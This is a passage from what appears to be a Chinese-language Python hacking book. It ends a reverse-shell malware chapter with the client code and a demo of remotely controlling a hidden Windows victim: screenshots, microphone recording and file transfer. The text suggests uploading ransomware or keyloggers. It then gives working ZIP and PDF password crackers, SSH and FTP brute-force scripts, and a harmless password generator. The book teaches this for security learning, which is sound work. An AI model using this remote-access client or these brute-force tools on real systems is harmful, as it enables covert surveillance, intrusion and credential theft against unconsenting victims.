    uname = platform.uname()
    output += f"System: {uname.system}\n"
    output += f"Node Name: {uname.node}\n"
    output += f"Release: {uname.release}\n"
    output += f"Version: {uname.version}\n"
    output += f"Machine: {uname.machine}\n"
    output += f"Processor: {uname.processor}\n"

    # Boot Time
    output += "=" * 40 + "Boot Time" + "=" * 40 + "\n"
    boot_time_timestamp = psutil.boot_time()
    bt = datetime.fromtimestamp(boot_time_timestamp)
    output += f"Boot Time: {bt.year}/{bt.month}/{bt.day} {bt.hour}:{bt.minute}:{bt.second}\n"

    # let's print CPU information
    output += "=" * 40 + "CPU Info" + "=" * 40 + "\n"
    # number of cores
    output += f"Physical cores: {psutil.cpu_count(logical=False)}\n"
    output += f"Total cores: {psutil.cpu_count(logical=True)}\n"
    # CPU frequencies
    cpufreq = psutil.cpu_freq()
    output += f"Max Frequency: {cpufreq.max:.2f}Mhz\n"
    output += f"Min Frequency: {cpufreq.min:.2f}Mhz\n"
    output += f"Current Frequency: {cpufreq.current:.2f}Mhz\n"
    # CPU Usage
    output += "CPU Usage Per Core:\n"
    for i, percentage in enumerate(psutil.cpu_percent(percpu=True, interval=1)):
        output += f"Core {i}: {percentage}%\n"
    output += f"Total CPU Usage: {psutil.cpu_percent()}%\n"

    # Memory Information
    output += "=" * 40 + "Memory Information" + "=" * 40 + "\n"
    # get the memory details
    svmem = psutil.virtual_memory()
    output += f"Total: {get_size(svmem.total)}\n"
    output += f"Available: {get_size(svmem.available)}\n"
    output += f"Used: {get_size(svmem.used)}\n"
    output += f"Percentage: {svmem.percent}%\n"
    output += "=" * 20 + "SWAP" + "=" * 20 + "\n"
    # get the swap memory details (if exists)
    swap = psutil.swap_memory()
    output += f"Total: {get_size(swap.total)}\n"
    output += f"Free: {get_size(swap.free)}\n"
    output += f"Used: {get_size(swap.used)}\n"
    output += f"Percentage: {swap.percent}%\n"

    # Disk Information
    output += "=" * 40 + "Disk Information" + "=" * 40 + "\n"
    output += "Partitions and Usage:\n"
    # get all disk partitions
    partitions = psutil.disk_partitions()
    for partition in partitions:
        output += f"=== Device: {partition.device} ===\n"
        output += f"  Mountpoint: {partition.mountpoint}\n"
        output += f"  File system type: {partition.fstype}\n"
        try:
            partition_usage = psutil.disk_usage(partition.mountpoint)
        except PermissionError:
            # this can be catched due to the disk that isn't ready
            continue
        output += f"  Total Size: {get_size(partition_usage.total)}\n"
        output += f"  Used: {get_size(partition_usage.used)}\n"
        output += f"  Free: {get_size(partition_usage.free)}\n"
        output += f"  Percentage: {partition_usage.percent}%\n"
    # get IO statistics since boot
    disk_io = psutil.disk_io_counters()
    output += f"Total read: {get_size(disk_io.read_bytes)}\n"
    output += f"Total write: {get_size(disk_io.write_bytes)}\n"

    # Network information
    output += "=" * 40 + "Network Information" + "=" * 40 + "\n"
    # get all network interfaces (virtual and physical)
    if_addrs = psutil.net_if_addrs()
    for interface_name, interface_addresses in if_addrs.items():
        for address in interface_addresses:
            output += f"=== Interface: {interface_name} ===\n"
            if str(address.family) == 'AddressFamily.AF_INET':
                output += f"  IP Address: {address.address}\n"
                output += f"  Netmask: {address.netmask}\n"
                output += f"  Broadcast IP: {address.broadcast}\n"
            elif str(address.family) == 'AddressFamily.AF_PACKET':
                output += f"  MAC Address: {address.address}\n"
                output += f"  Netmask: {address.netmask}\n"
                output += f"  Broadcast MAC: {address.broadcast}\n"
    # get IO statistics since boot
    net_io = psutil.net_io_counters()
    output += f"Total Bytes Sent: {get_size(net_io.bytes_sent)}\n"
    output += f"Total Bytes Received: {get_size(net_io.bytes_recv)}\n"

    # GPU information
    output += "=" * 40 + "GPU Details" + "=" * 40 + "\n"
    gpus = GPUtil.getGPUs()
    list_gpus = []
    for gpu in gpus:
        # get the GPU id
        gpu_id = gpu.id
        # name of GPU
        gpu_name = gpu.name
        # get % percentage of GPU usage of that GPU
        gpu_load = f"{gpu.load*100}%"
        # get free memory in MB format
        gpu_free_memory = f"{gpu.memoryFree}MB"
        # get used memory
        gpu_used_memory = f"{gpu.memoryUsed}MB"
        # get total memory
        gpu_total_memory = f"{gpu.memoryTotal}MB"
        # get GPU temperature in Celsius
        gpu_temperature = f"{gpu.temperature} °C"
        gpu_uuid = gpu.uuid
        list_gpus.append((
            gpu_id, gpu_name, gpu_load, gpu_free_memory, gpu_used_memory,
            gpu_total_memory, gpu_temperature, gpu_uuid
        ))
    output += tabulate(list_gpus, headers=("id", "name", "load", "free memory", "used memory", "total memory", "temperature", "uuid"))
    return output
```

我从 Python 教程中获取了大部分上述代码，用于获取系统和硬件信息；如果你想了解更多信息，可以查看它。

### 实例化客户端类

我们现在需要做的最后一件事是实例化我们的 `Client` 类并运行 `start()` 方法：

```python
if __name__ == "__main__":
    # while True:
    #     # keep connecting to the server forever
    #     try:
    #         client = Client(SERVER_HOST, SERVER_PORT, verbose=True)
    #         client.start()
    #     except Exception as e:
    #         print(e)
    client = Client(SERVER_HOST, SERVER_PORT)
    client.start()
```

好了！客户端代码也完成了。如果你还在这里并且很专注，那么你真的很想制作一个优秀的可工作的反向 shell，这就是了！

在我测试代码时，有时当客户端失去连接或任何其他可能中断服务器和客户端之间连接的情况时，事情可能会出错。这就是为什么我制作了上面注释掉的代码，它不断创建 `Client` 实例并重复调用 `start()` 函数，直到与服务器建立连接。

如果服务器没有响应（例如不在线），则会引发 `ConnectionRefusedError` 错误。因此，我们捕获错误，循环继续。

然而，注释掉的代码有一个缺点（这就是为什么它被注释掉）；如果服务器调用 `abort` 命令来摆脱此客户端，客户端将断开连接，但片刻后会重新连接。所以如果你不想要那个，不要使用注释掉的代码。

默认情况下，`self.verbose` 设置为 `False`，这意味着在服务器工作期间不打印任何消息。如果你希望客户端打印执行的命令和一些有用的信息，可以将其设置为 `True`。

## 运行程序

由于数据传输是通过套接字完成的，你可以在同一台机器或不同的机器上测试这两个程序。

在我的例子中，我有一台运行 Ubuntu 的云机器作为服务器（即攻击者），我的家庭机器将运行客户端代码（即目标受害者）。

服务器不得阻止 `5003` 端口，因此我必须在防火墙设置中允许它。由于我使用的是 Ubuntu，我将使用 `ufw`：

```bash
[server-machine]$ ufw allow 5003
```

安装所需的依赖项后，让我们运行服务器：

```bash
[server-machine]$ python server.py
Listening as 0.0.0.0:5003...
interpreter $>
```

如你所见，服务器现在正在监听传入连接，同时我仍然可以与我们制作的自定义程序进行交互。让我们使用 `help` 命令：

![](img/image-oajezynj.jpg)

好的，第一个表格包含我们可以在解释器中使用的命令；让我们使用 `list` 命令列出所有连接的客户端：

![](img/image-209gtqmh.jpg)

正如预期的那样，目前还没有连接的客户端。

转到我的机器，我将运行客户端代码，并在脚本的第一个参数中指定我的基于云的机器（即服务器）的公共 IP 地址：

```bash
[client-machine]$ python client.py 161.35.0.0
```

当然，这不是服务器的实际 IP 地址；出于安全目的，我使用的是网络 IP 地址而不是实际的机器 IP，所以它不会那样工作。

你会注意到客户端程序不打印任何内容，因为这就是它的目的。在现实世界中，这些反向 shell 应尽可能隐藏。如前所述，如果你想让它显示执行的命令和其他有用的信息，请考虑在 `Client` 构造函数中将 `verbose` 设置为 `True`。

回到服务器，我看到一个新的客户端已连接：

![](img/image-rwgam52a.png)

如果客户端已连接，你会感觉解释器已停止工作。别担心；这只是在 `input()` 函数之后执行的 `print()` 函数。你可以简单地按 Enter 键再次获取解释器提示，即使你可以在按 Enter 键之前仍然执行解释器命令。

这正在工作！让我们列出连接的机器：

![](img/image-a78anv9c.png)

我们有一台连接的机器。我们调用 `use` 命令并传递机器索引以在此处启动反向 shell：

![](img/image-p7wmckqj.jpg)

如你所见，提示从解释器更改为该机器的当前工作目录。它是一台 Windows 10 机器；因此，我需要使用 Windows 命令，测试 `dir` 命令：

![](img/image-nx8ej19e.jpg)

这就是我们一直在开发的 `client.py` 和 `server.py`。太好了，所以 Windows 10 命令工作正常。

我们总是可以在服务器机器上运行命令——而不是客户端——使用我们制作的 `local` 命令：

![](img/image-bv6ccwuh.jpg)

这些是在我的服务器机器上执行的命令，你可以从 `ls` 和 `pwd` 命令中得出结论。

现在让我们测试我们制作的自定义命令。从截取屏幕截图开始：

![](img/image-5mmbdvvy.png)

我执行了 `screenshot` 命令，它成功了。为了验证，我只需重新运行 `dir` 来检查 `test.png` 是否在那里，它确实在那里。

让我们下载文件：

![](img/image-pwjw93w8.png)

`download` 命令也运行得很好；让我们验证图像是否在服务器机器上：

![](img/image-178h0xk2.png)

太好了。现在让我们测试 `recordmic` 命令来录制默认麦克风：

![](img/image-x8cfyjib.jpg)

我传递了 `10` 来录制 10 秒；这将阻塞当前 shell 10 秒，并在文件保存后返回。让我们验证：

![](img/image-ycyfoogp.png)

下载它：

![](img/image-njhsz3a9.png)

太棒了，我们还可以将当前目录更改为任何我们想要的路径，例如系统文件：

![](img/image-hrbpc1yn.png)

我还执行了 `dir` 命令来查看系统文件。当然，除了使用 `dir` 列出之外，不要尝试在这里做任何事情。此演示的目的是展示程序的主要功能。

如果你运行 `exit` 返回到解释器并执行 `list`，你会看到 CWD（当前工作目录）更改也反映在那里。

让我们回到上一个目录，尝试将随机文件上传到客户端机器：

![](img/image-hjxp377j.png)

我在服务器机器上使用了 `dd` 命令来生成一个随机的 10MB 文件，用于测试 `upload` 命令。让我们验证它是否在那里：

![](img/image-pqhqcr15.png)

最后，在 Windows 资源管理器中验证所有上传的文件：

![](img/image-clrr71g0.png)

在现实世界中，你可能想要上传恶意程序，例如勒索软件、键盘记录器或任何其他恶意软件。

现在，你对这类程序的工作原理充满信心，并准备好了解这些可以窃取你的个人或凭据信息的程序。

这个反向 shell 有很多很酷的功能。然而，它并不完美。主要缺点之一是一切都是明文的。如果你发送图像，它是明文的，这意味着任何人都可以使用 MITM 攻击嗅探该数据。你的主要挑战之一是为这个程序的各个方面添加加密，例如使用基于 SSH 的安全复制协议（SCP）传输文件。

这个反向 shell 程序并不总是恶意的。我个人使用它来同时控制同一位置的多个机器，并在它们之间快速传输文件。

好了！这就是这个恶意软件的全部内容。下一章见！

## 章节总结

太棒了！在本章中，我们使用 Python 技能构建了三个高级恶意软件。我们首先创建了一个勒索软件，它使用密码加密和解密任何类型的文件或文件夹。然后，我们制作了一个键盘记录器，它监听按键并通过电子邮件发送或报告到文件。之后，我们构建了一个反向 shell，它可以执行 shell 命令并将结果发送到远程服务器。最后，我们为反向 shell 添加了许多功能，例如截取屏幕截图、录制麦克风、下载和上传文件等等。

# 第 3 章：构建密码破解器

密码破解器是一种工具或软件程序，用于恢复或“破解”丢失或遗忘的密码。网络安全专业人员经常使用这些工具来测试密码的强度或恢复丢失或遗忘的密码，以访问系统或帐户。然而，恶意行为者也可以使用它们来尝试未经授权访问系统或帐户。

有几种不同的方法可以执行密码破解，包括：

- **暴力破解**：尝试每种可能的字符组合来破解密码。
- **字典攻击**：使用字典来破解密码。使用最常见的密码作为字典并尝试破解密码。
- **混合攻击**：混合前两种攻击。

在本章中，我们将构建密码破解工具，允许用户指定单词列表，即要使用的密码列表。在这种情况下，我们让用户决定使用哪种破解技术。

我们将在以下领域制作密码破解器：

- **破解 ZIP 文件**：你可能已经知道，ZIP 文件是一种用于存储压缩文件的文件格式；这些文件可以使用密码压缩和解压缩。
- **破解 PDF 文档**：PDF 文件是一种用于存储文档的文件格式；这些文件可以使用密码保护。
- **暴力破解 SSH 服务器**：SSH 是一种安全 shell 协议，通常通过密码连接到远程服务器。我们将构建一个 Python 工具，从单词列表中读取并尝试猜测密码。
- **破解 FTP 服务器**：FTP 是一种文件传输协议，通常通过密码在远程服务器之间传输文件。类似地，我们将构建一个 Python 工具，从单词列表中读取并尝试预测密码。

## 破解 ZIP 文件

假设你负责调查一台嫌疑人的计算机，并发现一个似乎非常重要但受密码保护的 ZIP 文件。在本节中，你将学习编写一个简单的 Python 脚本，该脚本尝试使用字典攻击破解 zip 文件的密码。

请注意，在 Linux 中有更方便的工具来破解 zip 文件，例如 John the Ripper 或 fcrackzip（这个在线教程向你展示了如何使用它们）。此代码的目标是做同样的事情，但使用 Python 编程语言，因为它是一本 Python 实践书籍。

我们将使用 Python 内置的 `zipfile` 模块和第三方 `tqdm` 库来打印进度条：

```bash
$ pip install tqdm
```

如前所述，我们将使用字典攻击，这意味着我们需要一个单词列表来破解这个受密码保护的 zip 文件。我们将使用大型 RockYou 单词列表（大小约为 133MB）。如果你使用的是 Kali Linux，你可以在 `/usr/share/wordlists/rockyou.txt.gz` 路径下找到它。否则，你可以在这里下载它。

你也可以使用 `crunch` 工具根据你的指定生成自定义单词列表。

打开一个名为 `zip_cracker.py` 的新 Python 文件并继续：

```python
from tqdm import tqdm
import zipfile, sys
```

让我们从命令行参数中读取目标 zip 文件和单词列表路径：

```python
# the zip file you want to crack its password
zip_file = sys.argv[1]
# the password list path you want to use
wordlist = sys.argv[2]
```

要在 Python 中读取 zip 文件，我们使用 `zipfile.ZipFile()` 类，该类具有打开、读取、写入、关闭、列出和提取 zip 文件的方法（我们这里只使用 `extractall()` 方法）：

```python
# initialize the Zip File object
zip_file = zipfile.ZipFile(zip_file)
# count the number of words in this wordlist
n_words = len(list(open(wordlist, "rb")))
# print the total number of passwords
print("Total passwords to test:", n_words)
```

请注意，我们读取整个单词列表，然后只获取要测试的密码数量；这在 `tqdm` 中很有用，因此我们可以跟踪破解过程中的进度。以下是代码的其余部分：

```python
with open(wordlist, "rb") as wordlist:
    for word in tqdm(wordlist, total=n_words, unit="word"):
        try:
            zip_file.extractall(pwd=word.strip())
        except:
            continue
        else:
            print("[+] Password found:", word.decode().strip())
            exit(0)
print("[!] Password not found, try other wordlist.")
```

由于 `wordlist` 现在是一个 Python 生成器，使用 `tqdm` 不会提供太多进度信息；我引入了 `total` 参数来为 `tqdm` 提供有关文件中单词数量的信息。

我们打开 `wordlist`，逐个单词读取，并尝试将其作为密码来提取 zip 文件。读取整行将带有换行符。因此，我们使用 `strip()` 方法删除空白。

`extractall()` 方法将在密码不正确时引发异常，因此我们可以继续下一个密码。否则，我们打印正确的密码并退出程序。

检查我的结果：

```bash
root@rockikz:~$ gunzip /usr/share/wordlists/rockyou.txt.gz
root@rockikz:~$ python3 zip_cracker.py secret.zip /usr/share/wordlists/rockyou.txt
Total passwords to test: 14344395
  3%|▉              | 435977/14344395 [01:15<40:55, 5665.23word/s][+] Password found: abcdef12345
```

有超过 1400 万个真实密码需要测试，在我的 CPU 上每秒超过 5600 次测试。你可以在任何你想要的 ZIP 文件上尝试它。确保密码包含在列表中以测试代码。如果你愿意，你可以获得我使用的相同 ZIP 文件。

我在 Linux 上使用了 `gunzip` 命令来提取在 Kali Linux 上找到的 RockYou ZIP 文件。

如你所见，在我的例子中，我在大约 435K 次试验后找到了密码，在我的机器上大约花费了一分钟。请注意，RockYou 单词列表有超过 1400 万个单词，按频率排序的最常用密码。

你可能已经知道，Python 默认在单个 CPU 核心上运行。你可以使用内置的 `multiprocessing` 模块在机器的多个 CPU 核心上运行代码。例如，如果你有八个核心，你可能会获得高达 8 倍的加速。

## 破解 PDF 文件

让我们假设你获得了一个受密码保护的 PDF 文件，而访问它是你的首要任务，但不幸的是，你忘记了密码。

因此，在这个阶段，你将寻找能给你即时结果的最佳方法。在本节中，你将学习如何使用两种方法破解 PDF 文件：

- 使用 Python 暴力破解 PDF 文件。
- 提取 PDF 密码哈希并使用 John the Ripper 工具破解它。

在我们开始之前，让我们安装所需的库：

```bash
$ pip install pikepdf tqdm
```

### 使用 Pikepdf 暴力破解 PDF

`pikepdf` 是一个 Python 库，允许我们创建、操作和修复 PDF 文件。它提供了围绕 C++ QPDF 库的 Pythonic 包装器。我们不会使用 `pikepdf` 来做那个；我们只需要打开受密码保护的 PDF 文件。如果成功，则表示密码正确，否则将引发 `PasswordError` 异常：

```python
import pikepdf, sys
from tqdm import tqdm

# the target PDF file
pdf_file = sys.argv[1]
# the word list file
wordlist = sys.argv[2]
# load password list
passwords = [line.strip() for line in open(wordlist)]
# iterate over passwords
for password in tqdm(passwords, "Decrypting PDF"):
    try:
        # open PDF file
        with pikepdf.open(pdf_file, password=password) as pdf:
            # Password decrypted successfully, break out of the loop
            print("[+] Password found:", password)
            break
    except pikepdf._qpdf.PasswordError as e:
        # wrong password, just continue in the loop
        continue
```

首先，我们加载从命令行传递的单词列表文件。你也可以使用 RockYou 列表（如 ZIP 破解器代码所示）或其他大型单词列表。

接下来，我们遍历列表，并通过将 `password` 参数传递给 `pikepdf.open()` 方法来尝试使用每个密码打开文件，如果密码不正确，这将引发 `pikepdf._qpdf.PasswordError`。如果是这种情况，我们将继续测试下一个密码。

我们在这里使用 `tqdm` 只是为了打印剩余单词的进度。查看我的结果：

```bash
$ python pdf_cracker.py foo-protected.pdf /usr/share/wordlists/rockyou.txt
Decrypting PDF: 0.1%|█▏                          | 2137/14344395 [00:06<12:00:08, 320.70it/s][+] Password found: abc123
```

我们在 2137 次试验后找到了密码，大约花费了 6 秒。如你所见，它以接近 320 个单词/秒的速度运行。我们将在下一小节中了解如何提高此速率。

### 使用 John the Ripper 破解 PDF

John the Ripper 是一个免费且快速的密码破解软件工具，可在许多平台上使用。但是，我们将在此处使用 Kali Linux 操作系统，因为它已经预装了。

首先，我们需要一种方法从 PDF 文件中提取密码哈希，以便适合在 John 工具中破解。幸运的是，有一个 Python 脚本 `pdf2john.py` 可以做到这一点。让我们使用 `wget` 下载它：

![](img/image-m5zdd9k7.png)

将你的受密码保护的 PDF 放在当前目录中，我的名为 `foo-protected.pdf`，然后运行以下命令：

```bash
root@rockikz:~/pdf-cracking# python3 pdf2john.py foo-protected.pdf | sed "s/::.*$//" | sed "s/^.*://" | sed -r 's/^.{2}//' | sed 's/.\{1\}$//' > hash
```

这将把 PDF 密码哈希提取到一个名为 `hash` 的新文件中。以下是我的结果：

![](img/image-y9znnnsm.png)

将密码哈希保存到 `hash` 文件后，我使用 `cat` 命令将其打印到屏幕上。

最后，我们使用此哈希文件来破解密码：

![](img/image-jnc30h4c.png)

我们只需使用命令 `john [hashfile]`。如你所见，密码是 `012345`，它以 4503p/s 的速度被找到。

有关使用 Linux 破解 PDF 文档的更多信息，请查看此在线指南。

所以就是这样，我们的工作完成了，我们已经成功学习了如何使用两种方法破解 PDF 密码：`pikepdf` 和 John the Ripper。

## 暴力破解 SSH 服务器

同样，Linux 中有很多开源工具可以暴力破解 SSH，例如 Hydra、Nmap 和 Metasploit。但是，本节将教你如何从头开始使用 Python 制作 SSH 暴力破解脚本。

在本节中，我们将使用 `paramiko` 库，该库为我们提供了简单的 SSH 客户端接口。安装它：

```bash
$ pip install paramiko colorama
```

我们再次使用 `colorama` 来打印彩色文本。打开一个新的 Python 文件并导入所需的模块：

```python
import paramiko, socket, time
from colorama import init, Fore

# initialize colorama
init()
GREEN = Fore.GREEN
RED = Fore.RED
RESET = Fore.RESET
BLUE = Fore.BLUE
```

现在，让我们构建一个函数，该函数给定 `hostname`、`username` 和 `password`，告诉我们该组合是否正确：

```python
def is_ssh_open(hostname, username, password):
    # initialize SSH client
    client = paramiko.SSHClient()
    # add to know hosts
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(hostname=hostname, username=username, password=password, timeout=3)
    except socket.timeout:
        # this is when host is unreachable
        print(f"{RED}[!] Host: {hostname} is unreachable, timed out.{RESET}")
        return False
    except paramiko.AuthenticationException:
        print(f"[!] Invalid credentials for {username}:{password}")
        return False
    except paramiko.SSHException:
        print(f"{BLUE}[*] Quota exceeded, retrying with delay...{RESET}")
        # sleep for a minute
        time.sleep(60)
        return is_ssh_open(hostname, username, password)
    else:
        # connection was established successfully
        print(f"{GREEN}[+] Found combo: \n\tHOSTNAME: {hostname} \n\tUSERNAME: {username} \n\tPASSWORD: {password}{RESET}")
        return True
```

这里有很多内容需要介绍。首先，我们使用 `paramiko.SSHClient()` 类初始化 SSH 客户端，该类是与 SSH 服务器会话的高级表示。

其次，我们设置连接到没有已知主机密钥的服务器时的策略。我们使用了 `paramiko.AutoAddPolicy()`，这是一种自动将主机名和新主机密钥添加到本地主机密钥并保存的策略。

最后，我们尝试连接到 SSH 服务器并使用 `client.connect()` 方法进行身份验证，超时时间为 3 秒，此方法引发：

- `socket.timeout`：当主机在 3 秒内不可达时。
- `paramiko.AuthenticationException`：当用户名和密码组合不正确时。
- `paramiko.SSHException`：当在短时间内执行了大量登录尝试时，换句话说，服务器检测到这是某种密码猜测攻击，我们将知道这一点并休眠一分钟，然后使用相同的参数递归调用该函数。

如果未引发上述任何异常，则连接已成功建立，并且凭据正确，在这种情况下我们返回 `True`。

由于这是一个命令行脚本，我们将解析在命令行中传递的参数：

```python
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="SSH Bruteforce Python script.")
    parser.add_argument("host", help="Hostname or IP Address of SSH Server to bruteforce.")
    parser.add_argument("-P", "--passlist", help="File that contain password list in each line.")
    parser.add_argument("-u", "--user", help="Host username.")
    # parse passed arguments
    args = parser.parse_args()
    host = args.host
    passlist = args.passlist
    user = args.user
    # read the file
    passlist = open(passlist).read().splitlines()
    # brute-force
    for password in passlist:
        if is_ssh_open(host, user, password):
            # if combo is valid, save it to a file
            open("credentials.txt", "w").write(f"{user}@{host}:{password}")
            break
```

我们解析参数以获取 `hostname`、`username` 和密码列表文件，然后遍历单词列表中的所有密码。我在本地 SSH 服务器上运行了这个：

```bash
$ python bruteforce_ssh.py 192.168.1.101 -u test -P wordlist.txt
```

以下是屏幕截图：

![](img/image-y1e8jdzd.png)

`wordlist.txt` 是一个 Nmap 密码列表文件，包含超过 5000 个密码。我从 Kali Linux 操作系统中的 `/usr/share/wordlists/nmap.lst` 路径获取了它。你也可以使用我们在前面部分看到的其他单词列表，例如 RockYou。如果你想生成自定义单词列表，我建议你使用 Crunch 工具。

如果你已经有一个正在运行的 SSH 服务器，我建议你创建一个新用户进行测试（就像我做的那样），并将密码放入你将在此脚本中使用的列表中。

你会注意到；它比离线破解（如 ZIP 或 PDF）慢。在线服务器（如 SSH 或 FTP）上的暴力破解非常具有挑战性，如果你尝试太多次，服务器通常会阻止你的 IP。

## 暴力破解 FTP 服务器

我们将使用 Python 内置的 `ftplib` 模块，安装 `colorama`：

```bash
$ pip install colorama
```

现在，为了演示目的，我在本地网络中的一台运行 Linux 的机器上设置了一个 FTP 服务器。更准确地说，我安装了 `vsftpd` 程序（一个非常安全的 FTP 守护进程），这是一个用于类 Unix 系统的 FTP 服务器。

如果你想这样做，以下是我用来启动和准备它的命令：

```bash
root@rockikz:~$ sudo apt-get update
root@rockikz:~$ sudo apt-get install vsftpd
root@rockikz:~$ sudo service vsftpd start
```

然后确保你有一个用户，并且在 `/etc/vsftpd.conf` 文件中设置了 `local_enable=YES` 配置。

现在开始编码，打开一个新的 Python 文件并将其命名为 `bruteforce_ftp.py`：

```python
import ftplib, argparse
from colorama import Fore, init  # for fancy colors, nothing else

# init the console for colors (for Windows)
init()
# port of FTP, aka 21
port = 21
```

我们已经导入了库并设置了 FTP 的端口，即 21。

现在让我们编写核心函数，该函数接受 `host`、`user` 和 `password` 作为参数，并返回凭据是否正确：

```python
def is_correct(host, user, password):
    # initialize the FTP server object
    server = ftplib.FTP()
    print(f"[!] Trying", password)
    try:
        # tries to connect to FTP server with a timeout of 5
        server.connect(host, port, timeout=5)
        # login using the credentials (user & password)
        server.login(user, password)
    except ftplib.error_perm:
        # login failed, wrong credentials
        return False
    else:
        # correct credentials
        print(f"{Fore.GREEN}[+] Found credentials: ")
        print(f"\tHost: {host}")
        print(f"\tUser: {user}")
        print(f"\tPassword: {password}{Fore.RESET}")
        return True
```

我们使用 `ftplib.FTP()` 初始化 FTP 服务器对象，然后连接到该主机并尝试登录，当凭据不正确时，这将引发异常，因此如果引发，我们将返回 `False`，否则返回 `True`。

我将使用已知密码列表。随意使用我们在前面部分中使用的任何文件。我使用的是我在暴力破解 SSH 代码中使用的 Nmap 密码列表。它位于 `/usr/share/wordlists/nmap.lst` 路径。你可以在这里获取它。

你可以将 FTP 服务器的实际密码添加到列表中以测试程序。

现在让我们使用 `argparse` 模块来解析命令行参数：

```python
if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="FTP server bruteforcing script")
    parser.add_argument("host", help="Hostname of IP address of the FTP server to bruteforce.")
    parser.add_argument("-u", "--user", help="The host username")
    parser.add_argument("-P", "--passlist", help="File that contain the password list separated by new lines")
    args = parser.parse_args()
    # hostname or IP address of the FTP server
    host = args.host
    # username of the FTP server, root as default for linux
    user = args.user
    # read the wordlist of passwords
    passwords = open(args.passlist).read().split("\n")
    print("[+] Passwords to try:", len(passwords))
    # iterate over passwords one by one
    # if the password is found, break out of the loop
    for password in passwords:
        if is_correct(host, user, password):
            break
```

太好了！以下是我的运行：

```bash
$ python bruteforce_ftp.py 192.168.1.113 -u test -P wordlist.txt
```

输出：

![](img/image-3zvsaqwa.png)

## 制作密码生成器

正如你可能猜到的那样，在你的系统上拥有一个弱密码是非常危险的，因为你可能会发现你的密码作为数据泄露出现在互联网上。这就是为什么拥有一个强密码至关重要。

在本节中，你将学习如何使用 Python 中的 `secrets` 和 `random` 模块生成强密码。

密码生成器允许用户根据偏好创建随机和自定义的强密码。

我们将使用 `argparse` 模块来更轻松地解析用户提供的命令行参数。

让我们开始：

```python
import argparse, secrets, random, string
```

我们不需要安装任何东西，因为我们将使用的所有库都是 Python 内置的。

我们使用 `argparse` 模块来解析命令行参数，`string` 用于获取字符串类型，例如大写、小写、数字和标点符号，`random` 和 `secrets` 模块用于生成随机数据。

### 解析命令行参数

让我们初始化参数解析器：

```python
# Setting up the Argument Parser
parser = argparse.ArgumentParser(
    prog='Password Generator.',
    description='Generate any number of passwords with this tool.')
```

我们继续向解析器添加参数。前四个将是每种字符类型的数量；数字、小写、大写和特殊字符；我们还将这些参数的类型设置为整数：

```python
# Adding the arguments to the parser
parser.add_argument("-n", "--numbers", default=0, help="Number of digits in the PW", type=int)
parser.add_argument("-l", "--lowercase", default=0, help="Number of lowercase chars in the PW", type=int)
parser.add_argument("-u", "--uppercase", default=0, help="Number of uppercase chars in the PW", type=int)
parser.add_argument("-s", "--special-chars", default=0, help="Number of special chars in the PW", type=int)
```

接下来，如果用户希望传递密码的总字符数，而不是指定每种字符类型的精确数量，那么 `-t` 或 `--total-length` 参数处理此问题：

```python
# add total pw length argument
parser.add_argument("-t", "--total-length", type=int,
                    help="The total password length. If passed, it will ignore -n, -l, -u and -s, "
                    "and generate completely random passwords with the specified length")
```

以下两个参数是存储密码的输出文件和要生成的密码数量。数量将是一个整数，输出文件是一个字符串（默认）：

```python
# The amount is a number so we check it to be of type int.
parser.add_argument("-a", "--amount", default=1, type=int)
parser.add_argument("-o", "--output-file")
```

最后但同样重要的是，我们使用 `ArgumentParser` 类的 `parse_args()` 方法解析这些参数的命令行。如果我们不调用此方法，解析器将不会检查任何内容，也不会引发任何异常：

```python
# Parsing the command line arguments.
args = parser.parse_args()
```

### 开始生成

我们继续程序的主要部分：密码循环。在这里，我们生成用户指定数量的密码。

我们需要定义 `passwords` 列表来保存所有生成的密码：

```python
# list of passwords
passwords = []
# Looping through the amount of passwords.
for _ in range(args.amount):
```

在 `for` 循环中，我们首先检查是否传递了 `total_length`。如果是，我们直接使用指定的长度生成随机密码：

```python
    if args.total_length:
        # generate random password with the length
        # of total_length based on all available characters
        passwords.append("".join(
            [secrets.choice(string.digits + string.ascii_letters + string.punctuation) \
            for _ in range(args.total_length)]))
```

我们使用 `secrets` 模块而不是 `random` 模块来生成加密强度高的随机密码，更多详细信息请参见此在线教程。

否则，我们创建一个 `password` 列表，该列表首先保存所有可能的字母，然后是密码字符串：

```python
    else:
        password = []
```

我们将可能的字母、数字和特殊字符添加到 `password` 列表中。对于每种类型，我们检查它是否传递给解析器。我们从 `string` 模块获取相应的字母：

```python
        # how many numbers the password should contain
        for _ in range(args.numbers):
            password.append(secrets.choice(string.digits))
        # how many uppercase characters the password should contain
        for _ in range(args.uppercase):
            password.append(secrets.choice(string.ascii_uppercase))
        # how many lowercase characters the password should contain
        for _ in range(args.lowercase):
            password.append(secrets.choice(string.ascii_lowercase))
        # how many special characters the password should contain
        for _ in range(args.special_chars):
            password.append(secrets.choice(string.punctuation))
```

然后我们使用 `random.shuffle()` 函数来混合列表。这是就地完成的：

```python
        # Shuffle the list with all the possible letters, numbers and symbols.
        random.shuffle(password)
```

之后，我们用空字符串 `""` 连接结果字符，以便我们拥有它的字符串版本：

```python
        # Get the letters of the string up to the length argument and then join them.
        password = ''.join(password)
```

最后但同样重要的是，我们将此 `password` 附加到 `passwords` 列表中：

```python
        # append this password to the overall list of password.
        passwords.append(password)
```

### 保存密码

密码循环后，我们检查用户是否指定了输出文件。如果是，我们只需打开文件（如果不存在则创建）并写入密码列表：

```python
# Store the password to a .txt file.
if args.output_file:
    with open(args.output_file, 'w') as f:
        f.write('\n'.join(passwords))
```

在所有情况下，我们都打印密码：

```python
print('\n'.join(passwords))
```

## 运行代码

现在让我们使用脚本生成不同的密码组合。首先，打印帮助：

```bash
$ python password_generator.py --help
usage: Password Generator. [-h] [-n NUMBERS] [-l LOWERCASE] [-u UPPERCASE] [-s SPECIAL_CHARS] [-t TOTAL_LENGTH]
                           [-a AMOUNT] [-o OUTPUT_FILE]

Generate any number of passwords with this tool.

optional arguments:
  -h, --help            show this help message and exit
  -n NUMBERS, --numbers NUMBERS
                        Number of digits in the PW
  -l LOWERCASE, --lowercase LOWERCASE
                        Number of lowercase chars in the PW
  -u UPPERCASE, --uppercase UPPERCASE
                        Number of uppercase chars in the PW
  -s SPECIAL_CHARS, --special-chars SPECIAL_CHARS
                        Number of special chars in the PW
  -t TOTAL_LENGTH, --total-length TOTAL_LENGTH
                        The total password length. If passed, it will ignore -n, -l, -u and -s, and generate completely
                        random passwords with the specified length
  -a AMOUNT, --amount AMOUNT
